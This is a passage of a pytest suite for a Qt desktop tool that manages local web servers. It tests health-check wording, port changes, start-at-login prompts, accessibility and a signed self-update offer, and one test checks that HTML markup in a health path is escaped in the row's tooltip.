    lines = row._port.text().split("\n")
    assert lines[:2] == ["port 5002", "(confirmed)"]
    assert lines[2:] == ([] if line is None else line)
    assert row._state.text() == "running", "the answer leaked into the state cell"
    assert row._port.accessibleName() == spoken
    assert spoken in row.accessibleName()


@pytest.mark.parametrize(
    ("code", "text"),
    [
        (200, "HTTP 200\nOK"),
        (299, "HTTP 299\nOK"),
        (300, "HTTP 300\nredirects"),
        (302, "HTTP 302\nredirects"),
        (399, "HTTP 399\nredirects"),
        (400, "HTTP 400\nrefused"),
        (404, "HTTP 404\nnot found"),
        (499, "HTTP 499\nrefused"),
        (500, "HTTP 500\nserver error"),
        (599, "HTTP 599\nserver error"),
        (199, "HTTP 199"),
        (600, "HTTP 600"),
    ],
)
def test_the_answer_says_what_its_code_means(code, text) -> None:
    """LWSM-1418: a bare "HTTP 302" read as an error to the user on a site
    that was only sending `/` on to `/dashboard`. Each class of code gets a
    word; a code outside the classes gets none rather than a wrong one. Dies on
    a boundary moved by one, or on 404 falling into the class word."""
    answer = controller_module.HealthAnswer(code)
    assert mainwindow.health_text(answer) == text


def test_the_detail_says_what_the_code_means(qtbot) -> None:
    """LWSM-1418: the tooltip and description carry the same word as the cell."""
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            status=ProjectStatus.RUNNING,
            effective_port=5002,
            health=controller_module.HealthAnswer(302),
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

    assert "The site answered HTTP 302 (redirects) to /." in (
        row.accessibleDescription()
    )


def test_the_widest_port_wording_with_an_answer_still_fits_one_lens_view(
    qtbot, built, tmp_path
) -> None:
    """INV-10 of LWSM-1034: `test_the_widest_port_wording_still_fits_one_lens_view`
    with the widest answer added. Under the state word, `no response` measured
    73 px against the state column's 54 px floor."""
    window, _ = browser_window(
        qtbot,
        built,
        tmp_path,
        [
            dataclasses.replace(
                record("customer-dashboard-frontend-v2", 65535),
                port_conflicts=CONFLICT,
            )
        ],
    )
    with qtbot.waitExposed(window):
        window.show()
    window.resize(1400, window.height())
    qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
    row = rows_of(window)[0]
    assert row._view is not None
    row.update_from(
        dataclasses.replace(row._view, health=controller_module.HealthAnswer(None))
    )
    QApplication.processEvents()

    assert row._port.text() == "port 65535\n(sources differ)\nno response"
    assert row.browser_box.isVisible(), "the picker must actually be in the row"
    right_edge = lens_edge(row)
    assert right_edge <= READABLE_BAND_PX, (
        f"the row's controls end at x={right_edge}, outside the "
        f"{READABLE_BAND_PX} px lens the user has to read it through"
    )


def test_the_menu_turns_the_health_check_on_and_off(qtbot, built, tmp_path) -> None:
    """INV-11 of LWSM-1034: each trigger saves the switch and nothing else."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    action = row_named(window, "a").health_action
    assert not action.isChecked()

    action.trigger()
    assert controller.records()[0].health_check is True
    assert row_named(window, "a").health_action.isChecked()
    row_named(window, "a").health_action.trigger()

    assert [r.health_check for _path, records, _load in saves for r in records] == [
        True,
        False,
    ]
    assert controller.records()[0] == record("a", 3000)


# --- LWSM-1027: start at login, per project -----------------------------------


def login_window(qtbot, built, tmp_path, monkeypatch, check, answer=True):
    """A writable window whose launcher check and trust question are faked."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000), record("b", 3001)], saves
    )
    asked: list[tuple] = []
    trusted: list[tuple[Path, str]] = []
    monkeypatch.setattr(controller, "launcher_check", lambda path: check)
    monkeypatch.setattr(
        controller, "confirm_trust", lambda path, fp: trusted.append((path, fp))
    )

    def confirm(*args: object) -> bool:
        asked.append(args)
        return answer

    monkeypatch.setattr(window, "_confirm", confirm)
    return window, controller, saves, asked, trusted


def ticked(saves) -> list[list[bool]]:
    return [[r.start_at_login for r in records] for _path, records, _load in saves]


def test_ticking_a_confirmed_project_saves_it_without_asking(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, controller, saves, asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=None
    )

    row_named(window, "b").login_action.trigger()

    assert asked == []
    assert ticked(saves) == [[False, True]]
    assert row_named(window, "b").login_action.isChecked()
    assert "b will start when you log in" in window._banner_text.text()

    row_named(window, "b").login_action.trigger()
    assert ticked(saves)[-1] == [False, False]


def test_ticking_asks_about_an_unconfirmed_launcher_and_a_yes_trusts_it(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    refusal = Refusal(
        resolved="/srv/b/start.sh", argv=("./start.sh",), fingerprint="fp9", port=8123
    )
    window, _controller, saves, asked, trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=refusal
    )

    row_named(window, "b").login_action.trigger()

    assert [(args[1], args[4]) for args in asked] == [("/srv/b/start.sh", 8123)]
    assert trusted == [(Path("/srv/b"), "fp9")]
    assert ticked(saves) == [[False, True]]


def test_a_no_to_the_question_leaves_it_off_and_trusts_nothing(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    refusal = Refusal(resolved="/srv/b/start.sh", argv=("./start.sh",))
    window, _controller, saves, asked, trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=refusal, answer=False
    )

    row_named(window, "b").login_action.trigger()

    assert len(asked) == 1
    assert trusted == []
    assert saves == []
    assert not row_named(window, "b").login_action.isChecked()
    assert "b will not start when you log in" in window._banner_text.text()


def test_a_yes_that_could_not_be_saved_leaves_the_login_start_off(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1605 (review row 07.4). A login start runs in a new copy of the
    app, which knows only the saved answer, so an unsaved yes would fail at
    every login with nobody there. It is left off, and the user told why.

    Dies on ticking it anyway."""
    refusal = Refusal(
        resolved="/srv/b/start.sh", argv=("./start.sh",), fingerprint="fp9"
    )
    window, controller, saves, _asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=refusal
    )
    monkeypatch.setattr(
        controller, "confirm_trust", lambda path, fp: "No space left on device"
    )

    row_named(window, "b").login_action.trigger()

    assert saves == []
    assert not row_named(window, "b").login_action.isChecked()
    error = row_named(window, "b")._error
    assert error is not None and "No space left on device" in error.text()


def test_a_launcher_that_could_never_start_is_not_ticked(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, _controller, saves, asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check="b has no launcher recorded"
    )

    row_named(window, "b").login_action.trigger()

    assert asked == []
    assert saves == []
    assert not row_named(window, "b").login_action.isChecked()
    error = row_named(window, "b")._error
    assert error is not None and error.text() == "b has no launcher recorded"


def test_what_a_login_launch_missed_is_named_in_the_banner(
    qtbot, built, tmp_path
) -> None:
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])

    controller.login_start_missed.emit(("a", "b"))

    assert window._banner_text.text() == (
        "Not started when you logged in: a, b. Each one's row says why."
    )


def test_what_stopped_on_its_own_is_named_in_the_banner(qtbot, built, tmp_path) -> None:
    """LWSM-1555."""
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])

    controller.stopped_on_its_own.emit(("a",))

    assert window._banner_text.text() == "Stopped on its own: a. Its log says why."


@pytest.mark.parametrize(
    ("typed", "stored", "saved"),
    [
        ("/health", "/health", True),
        ("", None, True),
        (None, "/before", False),
        ("health", "/before", False),
    ],
    ids=["a page", "empty is the front page", "cancelled", "refused"],
)
def test_the_menu_changes_the_page_it_checks(
    qtbot, built, tmp_path, monkeypatch, typed, stored, saved
) -> None:
    """INV-11 of LWSM-1034: a page the loader would refuse is refused here,
    or the next start drops it and reports it."""
    saves: list = []
    window, controller = browser_window(
        qtbot,
        built,
        tmp_path,
        [dataclasses.replace(record("a", 3000), health_path="/before")],
        saves,
    )
    asked: list[tuple[str, str]] = []

    def ask(name: str, current: str) -> str | None:
        asked.append((name, current))
        return typed

    monkeypatch.setattr(window, "_ask_health_page", ask)
    row_named(window, "a").health_page_action.trigger()

    assert asked == [("a", "/before")]
    assert controller.records()[0].health_path == stored
    # The page and nothing else, as INV-11 says (LWSM-1398).
    assert controller.records()[0] == dataclasses.replace(
        record("a", 3000), health_path=stored
    )
    assert bool(saves) is saved
    if typed == "health":
        assert message_of(window) == "A page starts with / and has no spaces"


def test_a_hostile_page_reaches_the_detail_as_plain_text(qtbot) -> None:
    """INV-12 of LWSM-1034: the loader refuses such a page, so this guards the
    widget-side half — the row never renders what it is handed."""
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            status=ProjectStatus.RUNNING,
            effective_port=5002,
            health_path="/<b>x</b>\u0007",
            health=controller_module.HealthAnswer(None),
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

    detail = row.accessibleDescription()
    assert "\u0007" not in detail
    assert "�" in detail
    assert "The site gave no HTTP answer to /<b>x</b>\ufffd." in detail
    # Escaped for the tooltip's rich-text renderer: the tags are shown, not drawn.
    tooltip = row._port.toolTip()
    assert "&lt;b&gt;" in tooltip
    # And the control character replaced there too, as INV-12 says (LWSM-1398).
    assert "\u0007" not in tooltip
    assert "&lt;/b&gt;\ufffd." in tooltip, tooltip


# --- LWSM-1402: a slow start shows how long it has been starting -------------


def starting_view(seconds: float | None):
    from lwsm.controller import RowView

    return RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=5005,
        status=ProjectStatus.STARTING,
        supervised=True,
        starting_for=seconds,
    )


@pytest.mark.parametrize(
    ("seconds", "shown"),
    [
        (None, "starting"),
        (0.0, "starting (0s)"),
        (29.9, "starting (29s)"),
        (30.0, "starting (slow — 30s)"),
        (42.5, "starting (slow — 42s)"),
    ],
)
def test_a_starting_row_shows_how_long_it_has_been_starting(
    qtbot, seconds, shown
) -> None:
    """ADR-0004 § Slowness is not failure: while our child is alive and has
    bound nothing the project is `starting` with no deadline, "and the UI
    shows the elapsed time"; past a soft threshold, fixed at 30 s (user,
    2026-10-08), the label reads `starting (slow — 42s)`. It informs and never
    reclassifies. Never built until review-code 2026-10-08 L02-H1.

    Dies on dropping the counter, on a threshold other than 30 s, and on
    rounding up rather than counting whole seconds.
    """
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(starting_view(seconds), Theme.default())
    qtbot.addWidget(row)

    assert row._state.text() == shown


def test_the_starting_counter_is_announced_once_when_slow_not_every_second(
    qtbot, announcements
) -> None:
    """`design-accessibility.md`: "A state change announces itself once, not per
    poll". The visible counter changes every second, so the spoken name carries
    the state without it — `starting`, then `starting (slow)` once, as the
    threshold passes.

    Dies on building the spoken name from the label with its counter.
    """
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(starting_view(1.0), Theme.default())
    qtbot.addWidget(row)
    announcements.clear()

    for second in range(2, 30):
        row.update_from(starting_view(float(second)))
    assert announcements == [], "a counter tick was announced"
    assert row.accessibleName().startswith("starting, ")

    for second in range(30, 36):
        row.update_from(starting_view(float(second)))
    assert len(announcements) == 1, "passing the threshold is one announcement"
    assert row.accessibleName().startswith("starting (slow), ")


@pytest.mark.parametrize(
    ("usual", "seconds", "shown", "spoken"),
    [
        (40, 12.0, "starting (12s of about 40s)", "starting, usually about 40 seconds"),
        (40, 45.0, "starting (45s of about 40s)", "starting, usually about 40 seconds"),
        (40, 60.0, "starting (slow — 60s)", "starting (slow)"),
        (10, 20.0, "starting (20s of about 10s)", "starting, usually about 10 seconds"),
    ],
    ids=["early", "past usual, not slow", "half again past usual", "the floor"],
)
def test_a_starting_row_says_its_usual_time(usual, seconds, shown, spoken) -> None:
    """LWSM-1403 INV-7, § 4.5's tables: the row is slow only at half again its
    usual time, and never sooner than a project with no history. Dies on a
    threshold that ignores the usual time (45 s reads slow), or drops the
    floor (the 10 s project reads slow at 20 s)."""
    view = dataclasses.replace(starting_view(seconds), usual_start_seconds=usual)

    assert mainwindow.state_text(view) == shown
    assert mainwindow.state_spoken(view) == spoken


# --- LWSM-1014: change a project's port from the window ----------------------


@pytest.mark.parametrize(
    ("typed", "override", "confirmed", "message"),
    [
        ("6100", 6100, None, "a uses port 6100 from its next start"),
        ("", None, None, "a uses its detected port from its next start"),
        ("8080", 8080, 5002, "a uses port 8080 from its next start"),
        (None, 8080, 5002, ""),
        ("80", 8080, 5002, "A port is a whole number from 1024 to 65535"),
    ],
    ids=["a new port", "empty removes it", "unchanged", "cancelled", "refused"],
)
def test_the_menu_changes_the_port(
    qtbot, built, tmp_path, monkeypatch, typed, override, confirmed, message
) -> None:
    """Validated at entry against 1024–65535 and saved, so it survives a
    restart; the confirmed port goes whenever the override changes (LWSM-1038
    § 4.4), and stays when it does not. A refused or cancelled entry saves
    nothing."""
    saves: list = []
    before = dataclasses.replace(
        record("a", 3000), port_override=8080, confirmed_port=5002
    )
    window, controller = browser_window(qtbot, built, tmp_path, [before], saves)
    asked: list[tuple[str, str]] = []

    def ask(name: str, entry: str, _note: str) -> str | None:
        asked.append((name, entry))
        return typed

    monkeypatch.setattr(window, "_ask_port", ask)
    row_named(window, "a").change_port_action.trigger()

    assert asked == [("a", "8080")], "the entry starts at the current override"
    assert controller.records()[0] == dataclasses.replace(
        before, port_override=override, confirmed_port=confirmed
    )
    assert message_of(window) == message
    if typed not in (None, "80"):
        assert saves, "a stored override is what survives a restart"
        assert saves[-1][1][0].port_override == override
    else:
        assert not saves


def test_the_entry_starts_at_the_effective_port_when_none_was_set(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """With no override, the port the app would use is the useful default."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    asked: list[str] = []
    monkeypatch.setattr(
        window, "_ask_port", lambda _name, entry, _note: asked.append(entry)
    )

    row_named(window, "a").change_port_action.trigger()

    assert asked == ["3000"]


def test_the_entry_offers_a_free_port_and_says_so(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1037. The field holds the suggestion, and the note says what it is
    and what the port is now, since the field no longer shows that."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000), record("b", 3001)], saves
    )
    controller._on_snapshot(PortSnapshot(frozenset({3002})))
    asked: list[tuple[str, str]] = []

    def ask(_name: str, entry: str, note: str) -> str | None:
        asked.append((entry, note))
        return entry

    monkeypatch.setattr(window, "_ask_port", ask)
    row_named(window, "a").change_port_action.trigger()

    assert asked == [
        ("3003", "Now port 3000. Suggested: 3003, free and used by no other project.")
    ]
    assert controller.records()[0].port_override == 3003, "accepted, it is saved"


@pytest.mark.parametrize(
    ("note", "starts_with"),
    [("Suggested: 8000.", "Suggested: 8000.\nPort for a,"), ("", "Port for a,")],
    ids=["with a note", "without one"],
)
def test_the_real_dialog_is_given_the_entry_and_the_note(
    qtbot, built, tmp_path, monkeypatch, note, starts_with
) -> None:
    """Every other test here replaces `_ask_port`, so this one reads what the
    modal dialog is actually handed."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    handed: list[tuple[str, str]] = []
    answer = mainwindow.QDialog.DialogCode.Accepted

    def answered(dialog) -> int:
        handed.append((dialog.labelText(), dialog.textValue()))
        dialog.setTextValue("8123")
        return answer

    monkeypatch.setattr(mainwindow, "_answered", answered)

    assert window._ask_port("a", "8000", note) == "8123"
    assert handed[0][0].startswith(starts_with)
    assert handed[0][1] == "8000"

    answer = mainwindow.QDialog.DialogCode.Rejected
    assert window._ask_port("a", "8000", note) is None


def test_the_suggestion_is_never_imposed(qtbot, built, tmp_path, monkeypatch) -> None:
    """The user's own number wins, and cancelling changes nothing."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    controller._on_snapshot(PortSnapshot(frozenset()))

    monkeypatch.setattr(window, "_ask_port", lambda *_: None)
    row_named(window, "a").change_port_action.trigger()
    assert controller.records()[0].port_override is None
    assert not saves

    monkeypatch.setattr(window, "_ask_port", lambda *_: "4000")
    row_named(window, "a").change_port_action.trigger()
    assert controller.records()[0].port_override == 4000


def test_the_entry_claims_nothing_when_the_ports_are_unread(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """§ O5: with no socket table there is no suggestion and no note."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    asked: list[tuple[str, str]] = []

    def ask(_name: str, entry: str, note: str) -> None:
        asked.append((entry, note))

    monkeypatch.setattr(window, "_ask_port", ask)
    row_named(window, "a").change_port_action.trigger()

    assert asked == [("3000", "")]


def test_a_port_conflict_offers_change_port_beside_the_warning(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1013's "offer to reassign", built here: the warning on the row gets
    a "Change port…" button that opens the same entry as the menu. Named for a
    screen reader, reachable by Tab straight after Open (`§ O8`), and gone
    with the warning."""
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    row = row_named(window, "a")
    opened: list[Path] = []
    monkeypatch.setattr(window, "change_port", opened.append)

    controller.action_failed.emit(row._view.path, "a: port 3000 is in use")
    controller.port_taken.emit(row._view.path)

    button = row._port_button
    assert button is not None
    assert button.text() == "Change port…"
    assert button.accessibleName() == "Change the port of a"
    assert button.focusPolicy() & Qt.FocusPolicy.TabFocus
    # The row's last Tab stop, its stops still in one run: created last, it
    # would otherwise sit at the end of the whole window's chain.
    window.show()
    stops = tab_stops(window)
    mine = [i for i, w in enumerate(stops) if w is row or row.isAncestorOf(w)]
    assert mine == list(range(mine[0], mine[-1] + 1)), "the row's stops are split"
    assert stops[mine[-1]] is button
    assert button.width() >= MIN_TARGET_PX

    button.click()
    assert opened == [row._view.path]

    row.clear_error()
    assert row._port_button is None


def test_a_failure_that_is_not_a_taken_port_offers_no_port_change(
    qtbot, built, tmp_path
) -> None:
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    row = row_named(window, "a")

    controller.action_failed.emit(row._view.path, "a has no launcher recorded")

    assert row._port_button is None


# --- LWSM-1518: a row's own buttons, its failure, and its browser list --------


def focused_row_window(qtbot, built):
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitActive(window):
        window.activateWindow()
    return window, controller, rows_of(window)[0]


def test_removing_the_focused_change_port_button_keeps_focus_on_the_row(
    qtbot, built
) -> None:
    """The keyboard path: Change port..., the dialog closes and focus returns
    to the button, the new port changes the row and the button is deleted.
    Qt then moves focus wherever it likes; the row is where the user was."""
    _, controller, row = focused_row_window(qtbot, built)
    controller.action_failed.emit(row._view.path, "port 5005 is taken")
    row.offer_port_change()
    qtbot.wait(20)
    row._port_button.setFocus()
    assert row._port_button.hasFocus(), "the fixture must focus the button"

    row.update_from(dataclasses.replace(row._view, effective_port=5006))

    assert row._port_button is None
    assert row.hasFocus(), f"focus went to {QApplication.focusWidget()!r}"


def test_removing_the_focused_view_output_button_keeps_focus_on_the_row(
    qtbot, built
) -> None:
    _, _, row = focused_row_window(qtbot, built)
    row.update_from(dataclasses.replace(row._view, status=ProjectStatus.FAILED))
    assert row.output_button is not None, "precondition"
    qtbot.wait(20)
    row.output_button.setFocus()
    assert row.output_button.hasFocus(), "the fixture must focus the button"

    row.update_from(dataclasses.replace(row._view, status=ProjectStatus.STOPPED))

    assert row.output_button is None
    assert row.hasFocus(), f"focus went to {QApplication.focusWidget()!r}"


def test_a_failure_outlives_changes_that_do_not_move_the_state(qtbot, built) -> None:
    """Any RowView change cleared it, so the starting counter (once a second)
    or picking a browser erased a failure before it could be read. A new
    state or a new port still clears it: the message described the old one."""
    _, controller, row = focused_row_window(qtbot, built)
    controller.action_failed.emit(row._view.path, "it would not start")
    qtbot.wait(20)
    assert row.error_rect() is not None, "precondition"

    for change in (
        {"browser": "brave.desktop"},
        {"health_check": True},
        {"holder_pid": 4321},
    ):
        row.update_from(dataclasses.replace(row._view, **change))
        assert row.error_rect() is not None, f"{change} wiped the failure"

    row.update_from(dataclasses.replace(row._view, effective_port=5006))
    assert row.error_rect() is None, "a new port kept a failure about the old one"


def test_a_row_with_a_chosen_browser_reports_no_list_item_focused(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1504's false 'focused', by the refresh route: update_from sets the
    index under a signal blocker, and Qt moves the list's current item before
    the signal the clearing hangs off, so the blocker kept the move."""
    window, _ = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "brave.desktop")]
    )
    box = row_named(window, "a").browser_box
    assert box.currentText() == "Brave", "precondition"

    assert _picker_items_reporting_focus(box) == []


# --- LWSM-1548: the AppImage's self-update offer ------------------------------


def _update_release(version: tuple[int, int, int]) -> update.Release:
    url = "https://github.invalid/LocalWebServerManager.AppImage"
    return update.Release(version, f"notes {version}", url, url + ".sig", 10)


@pytest.fixture
def release_key(monkeypatch) -> None:
    """A committed key, so `update.offer` can offer anything at all."""
    import base64

    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

    raw = (
        Ed25519PrivateKey.generate()
        .public_key()
        .public_bytes(Encoding.Raw, PublicFormat.Raw)
    )
    monkeypatch.setattr(
        update_key, "RELEASE_PUBLIC_KEY_B64", base64.b64encode(raw).decode()
    )


def _update_window(
    qtbot,
    built,
    *,
    appimage: bool = True,
    check_on_start: bool = True,
    skipped: tuple[int, int, int] | None = None,
    saved: list[str] | None = None,
    window_size: tuple[int, int] | None = None,
    saved_sizes: list[tuple[int, int]] | None = None,
) -> MainWindow:
    controller = build_controller(built, [], FakeProbe())
    updates = (
        mainwindow.UpdateContext(
            appimage="/apps/LocalWebServerManager.AppImage",
            installed=(0, 5, 1),
            check_on_start=check_on_start,
            skipped=skipped,
            save_skip=(saved if saved is not None else []).append,
            window_size=window_size,
            save_window_size=(saved_sizes if saved_sizes is not None else []).append,
        )
        if appimage
        else None
    )
    window = MainWindow(controller, Theme.default(), [], updates=updates)
    qtbot.addWidget(window)
    return window


@pytest.mark.parametrize(
    ("appimage", "check_on_start", "calls"),
    [(False, True, []), (True, False, []), (True, True, [False])],
    ids=["checkout", "appimage-off", "appimage-on"],
)
def test_the_start_up_check_runs_only_for_an_appimage_with_it_on(
    qtbot, built, monkeypatch, appimage, check_on_start, calls
) -> None:
    """LWSM-1548 INV-15: a checkout makes no request at all."""
    seen: list[bool] = []
    monkeypatch.setattr(
        MainWindow, "check_for_updates", lambda self, manual: seen.append(manual)
    )
    window = _update_window(
        qtbot, built, appimage=appimage, check_on_start=check_on_start
    )
    window.show()
    qtbot.waitExposed(window)
    qtbot.wait(50)
    window.hide()
    window.show()
    qtbot.wait(50)

    assert seen == calls
    has_entry = window._check_updates_action is not None
    assert has_entry is appimage


def _drive_check(window: MainWindow, monkeypatch, *, manual, status, body) -> None:
    """Run the real check with the request replaced by an injected reply."""
    from lwsm.update_fetch import Download

    monkeypatch.setattr(Download, "start", lambda self: None)
    window.check_for_updates(manual=manual)
    check = window._update_check
    assert check is not None
    check.download.receive(body)
    check.download.complete(
        error=status != 200, status=status, final_url="https://api.github.invalid"
    )


@pytest.mark.parametrize(
    ("status", "body", "wording"),
    [
        (403, b'{"message": "rate limited"}', "Couldn't reach GitHub"),
        (200, b"<html>", "Couldn't read GitHub's reply."),
        (200, b'{"message": "moved"}', "Couldn't read GitHub's reply."),
        (200, b"[]", "No update is ready to install."),
    ],
    ids=["403", "not-json", "object", "nothing-newer"],
)
def test_a_failed_check_is_silent_at_start_up_and_said_when_asked(
    qtbot, built, monkeypatch, release_key, status, body, wording
) -> None:
    """LWSM-1548 INV-15 and § 4.4."""
    window = _update_window(qtbot, built)

    _drive_check(window, monkeypatch, manual=False, status=status, body=body)
    assert window._update_banner.isHidden()
    assert window._banner.isHidden()

    _drive_check(window, monkeypatch, manual=True, status=status, body=body)
    assert window._update_banner.isHidden()
    assert wording in window._banner_text.text()


def _offer(window: MainWindow, version, *, manual: bool = False) -> None:
    window.on_update_releases([_update_release(version)], manual)


def test_an_offer_shows_the_update_banner_beside_the_message(
    qtbot, built, release_key
) -> None:
    window = _update_window(qtbot, built)
    window.set_status_message("something else")

    _offer(window, (0, 6, 0))

    assert not window._update_banner.isHidden()
    assert "0.6.0" in window._update_banner_text.text()
    assert window._banner_text.text() == "something else"
    assert window._update_banner_open.accessibleName()


def test_skip_persists_and_silences_only_that_version(
    qtbot, built, release_key
) -> None:
    """LWSM-1548 INV-16: stored, so a new window does not offer it again; a
    manual check does; a newer version is offered."""
    saved: list[str] = []
    window = _update_window(qtbot, built, saved=saved)
    _offer(window, (0, 6, 0))
    window._skip_update((0, 6, 0))
    assert saved == ["0.6.0"]
    assert window._update_banner.isHidden()

    again = _update_window(qtbot, built, skipped=update.parse_version(saved[-1]))
    _offer(again, (0, 6, 0))
    assert again._update_banner.isHidden()

    monkeypatched_open: list[int] = []
    again.open_update_window = lambda: monkeypatched_open.append(1)  # type: ignore[method-assign]
    _offer(again, (0, 6, 0), manual=True)
    assert not again._update_banner.isHidden()
    assert monkeypatched_open == [1]

    newer = _update_window(qtbot, built, skipped=(0, 6, 0))
    _offer(newer, (0, 7, 0))
    assert not newer._update_banner.isHidden()


@pytest.mark.parametrize(
    ("listed", "says_missing"),
    [([(0, 7, 0), (0, 6, 0)], True), ([(0, 7, 0), (0, 5, 1)], False)],
)
def test_the_update_window_names_versions_github_did_not_list(
    qtbot, built, release_key, listed, says_missing
) -> None:
    """LWSM-1553: installed is 0.5.1; a list reaching no lower than 0.6.0 may
    be missing releases, one holding 0.5.1 is not."""
    window = _update_window(qtbot, built)
    window.on_update_releases([_update_release(v) for v in listed], False)
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None
    text = dialog._notes.document().toPlainText()
    assert ("are not listed here" in text) is says_missing


def test_later_stores_nothing(qtbot, built, release_key) -> None:
    saved: list[str] = []
    window = _update_window(qtbot, built, saved=saved)
    _offer(window, (0, 6, 0))

    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None and dialog.isVisible()
    dialog._later.click()

    assert saved == []
    assert not window._update_banner.isHidden()


def test_skip_from_the_window_reaches_the_saver(qtbot, built, release_key) -> None:
    saved: list[str] = []
    window = _update_window(qtbot, built, saved=saved)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None

    dialog._skip.click()

    assert saved == ["0.6.0"]
    assert window._update_banner.isHidden()


def test_the_update_window_opens_at_the_remembered_size(
    qtbot, built, release_key
) -> None:
    """LWSM-1582: the stored size reaches the window."""
    window = _update_window(qtbot, built, check_on_start=False, window_size=(500, 300))
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))

    window.open_update_window()

    dialog = window._update_dialog
    assert dialog is not None
    assert dialog.size() == QSize(500, 300)


def test_a_readable_theme_comes_back_from_the_update_window_alone(
    qtbot, built, release_key
) -> None:
    """LWSM-1630 INV-8: a manual check answered after the window went to the
    tray opens the Update window with nothing else on screen."""
    for leftover in QApplication.topLevelWidgets():
        leftover.hide()
    window = _update_window(qtbot, built)
    window.set_theme("graphite")
    window.show()
    window.set_hides_to_tray(True)
    window.close()
    _offer(window, (0, 6, 0), manual=True)
    dialog = window._update_dialog
    assert dialog is not None and dialog.isVisible() and not window.isVisible()
    with qtbot.waitActive(dialog):
        dialog.activateWindow()

    qtbot.keyClick(
        dialog,
        Qt.Key.Key_T,
        Qt.KeyboardModifier.ControlModifier | Qt.KeyboardModifier.ShiftModifier,
    )

    assert window.theme_id() == DEFAULT_THEME


def test_a_resized_update_window_is_remembered(qtbot, built, release_key) -> None:
    """LWSM-1582: the size the user gives it is saved on Later, and the next
    window this session opens, for a newer offer, opens at it."""
    sizes: list[tuple[int, int]] = []
    window = _update_window(qtbot, built, check_on_start=False, saved_sizes=sizes)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None
    dialog.resize(520, 310)

    dialog._later.click()

    assert sizes == [(520, 310)]
    _offer(window, (0, 7, 0))
    window.open_update_window()
    assert window._update_dialog is not dialog
    assert window._update_dialog.size() == QSize(520, 310)


def test_closing_the_app_saves_an_open_update_window_size(
    qtbot, built, release_key
) -> None:
    """Update now ends by closing the main window with the Update window still
    open, so the size must be saved on that path too (LWSM-1582)."""
    sizes: list[tuple[int, int]] = []
    window = _update_window(qtbot, built, check_on_start=False, saved_sizes=sizes)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None
    dialog.resize(530, 320)

    window.close()

    assert sizes == [(530, 320)]


class Waiter:
    """Stands in for the relaunch `update.relaunch` starts: a real pipe, on which
    a test says the waiter runs, or that it ended without a word."""

    def __init__(self) -> None:
        self.targets: list[Path] = []
        heard, self._said = os.pipe()
        self.relaunch = update.Relaunch(heard)

    def start(self, target: Path) -> update.Relaunch:
        self.targets.append(target)
        return self.relaunch

    def runs(self) -> None:
        os.write(self._said, b"ready\n")

    def ends(self) -> None:
        if self._said >= 0:
            os.close(self._said)
            self._said = -1

    def listened_to(self) -> bool:
        """Whether the window still holds its end open."""
        try:
            os.fstat(self.relaunch.fileno())
        except OSError:
            return False
        return True


@pytest.fixture
def waiter(monkeypatch) -> Iterator[Waiter]:
    standing_in = Waiter()
    monkeypatch.setattr(update, "relaunch", standing_in.start)
    yield standing_in
    standing_in.ends()


@pytest.fixture
def told(monkeypatch) -> list[str]:
    """What a message box said, none of them shown."""
    from PySide6.QtWidgets import QMessageBox

    texts: list[str] = []

    def capture(box: QMessageBox) -> int:
        texts.append(box.text())
        return QMessageBox.StandardButton.Ok

    monkeypatch.setattr(QMessageBox, "exec", capture)
    return texts


def test_an_installed_update_relaunches_and_closes(
    qtbot, built, release_key, waiter: Waiter, told: list[str]
) -> None:
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
